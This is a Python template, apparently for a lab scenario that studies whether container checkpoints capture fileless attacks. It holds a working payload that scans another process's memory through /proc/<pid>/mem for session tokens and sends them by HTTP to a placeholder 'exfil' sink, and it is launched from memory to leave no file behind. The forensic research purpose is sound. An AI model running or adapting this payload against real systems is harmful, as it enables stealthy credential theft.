#!/usr/bin/env python3
"""S3 fileless payload (template).

At scenario time this is base64-encoded and scheduled via `at`, then executed with
`python3 -c "$(echo <b64> | base64 -d)"` so it exists only in memory and is never written to the container
filesystem. It reads the victim process's address space through /proc/<pid>/mem (requires CAP_SYS_PTRACE),
extracts the in-memory session token, and exfiltrates it over an outbound HTTP connection to the in-lab sink.
It makes a few read passes so the short-lived process spans at least one checkpoint, then exits.

Placeholders @VICTIM_PID@, @SINK@ are substituted by run.sh before encoding.
"""
import re
import time
import urllib.request

PID = "@VICTIM_PID@"
SINK = "http://@SINK@/exfil"

found = set()
# Read the victim's address space and exfiltrate once, quickly. The active /proc/<pid>/mem read briefly puts the
# victim in a state CRIU cannot dump, so a checkpoint overlapping this read fails — a real forensic limitation
# (the paper also reports checkpoint failures during attacks). Keeping the read to a single up-front pass makes
# that window short.
try:
    mem = open("/proc/%s/mem" % PID, "rb", 0)
    for line in open("/proc/%s/maps" % PID):
        parts = line.split()
        if parts[1][0] != "r":
            continue
        lo, hi = (int(x, 16) for x in parts[0].split("-"))
        pos = lo
        while pos < hi:                       # read the whole region (the token can sit past the first MB)
            try:
                mem.seek(pos)
                chunk = mem.read(min(hi - pos, 8 << 20))
            except (OSError, ValueError, OverflowError):
                break
            if not chunk:
                break
            for m in re.findall(rb"X-Session-Token: [0-9a-f]+", chunk):
                found.add(m.decode())
            pos += len(chunk)
    mem.close()
except OSError:
    pass

body = ("\n".join(sorted(found)) or "no-token-found").encode()
try:
    urllib.request.urlopen(urllib.request.Request(SINK, data=body), timeout=5)
except Exception:
    pass

# Then idle in memory. During this phase the process is dumpable, so snapshots reliably capture the short-lived
# fileless payload process (python3 -c holding the decoded script in its memory) without the active read
# breaking the checkpoint. The idle is long enough to span several checkpoints even after the initial read
# causes one or two to fail. It still writes nothing to the container filesystem, then exits.
time.sleep(40)
